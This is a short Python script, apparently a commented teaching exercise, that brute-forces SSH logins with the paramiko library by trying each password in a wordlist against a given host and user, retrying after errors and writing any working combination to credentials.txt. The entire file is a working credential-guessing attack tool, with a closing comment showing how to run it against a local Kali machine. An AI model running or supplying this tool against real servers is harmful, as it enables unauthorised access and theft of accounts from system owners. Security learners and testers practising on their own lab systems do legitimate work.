# Imports the paramiko library, which is used for making SSH connections.
import paramiko
# Imports the socket library, which provides low-level networking interfaces.
import socket
# Imports the time module, which provides various time-related functions.
import time
# Imports init and Fore from the colorama module. colorama is used to produce colored terminal text. init initializes colorama, and Fore provides foreground color definitions.
from colorama import init, Fore
# Initializes colorama to enable colored output in the terminal
init()
import argparse

GREEN = Fore.GREEN
BLUE = Fore.BLUE
RESET = Fore.RESET
RED = Fore.RED

# Defines a function to check if an SSH connection can be established with the given hostname, username, and password. Hostname is IP address

def is_ssh_open(hostname, username, password):
    # Creates a new SSH client.
    client = paramiko.SSHClient()
    # Automatically adds the host key for the SSH server if it is missing.
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        #Attempts to connect to the SSH server with the provided credentials and a timeout of 3 seconds.
        client.connect(hostname=hostname, username=username, password=password, timeout=3)
    # Catches a socket timeout exception.
    except socket.timeout:
        # Prints an error message in red indicating that the host is unreachable.
        print(f"{RED}[-] Host: {hostname} is unreachable. Time out. {RESET}")
        # Returns False to indicate that the connection attempt failed.
        return False
    except paramiko.AuthenticationException:
        # Prints an error message indicating that the provided credentials are invalid.
        print(f"[-] Invalid credentials for {username}:{password}")
    except paramiko.SSHException:
        # Prints a message in blue indicating that the script will retry after a delay.
        print(f"{BLUE} [*] Retrying with delay...{RESET}")
        # Pauses execution for 60 seconds before retrying.
        time.sleep(60)
        return is_ssh_open(hostname, username, password)
    else:
        # Prints a success message in green indicating that valid credentials were found.
        print(f"{GREEN} Found combo: \n\tHOSTNAME: {hostname}\n\tUSERNAME: {username}\n\tPASSWORD: {password}{RESET}")
        #  Returns True to indicate that the connection attempt was successful.
        return True

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="SSH Bruteforce.")
    parser.add_argument("host", help="Hostname or IP address of SSH Server.")
    parser.add_argument("-p", "--passlist", help="Passwords file for brute force.")
    parser.add_argument("-u", "--user", help="Host username.")
    
    args = parser.parse_args()
    host = args.host
    passlist = args.passlist
    user = args.user

    # Reads the password list file and splits it into a list of passwords.
    passlist = open(passlist).read().splitlines()
    # Iterates over each password in the list.
    for password in passlist:
        # Checks if the SSH connection is successful with the current password.
        if is_ssh_open(host, user, password):
            # Writes the valid credentials to a file named credentials.txt.
            open("credentials.txt", "w").write(f"{user}@{host}:{password}")
            break

# to run this, go to kali linux, into terminal, type sudo systemctl start ssh, and run the code with the command:
# example only: python3 .\ssh_brute.py 192.168.0.64 -u kali -p .\wordlist.txt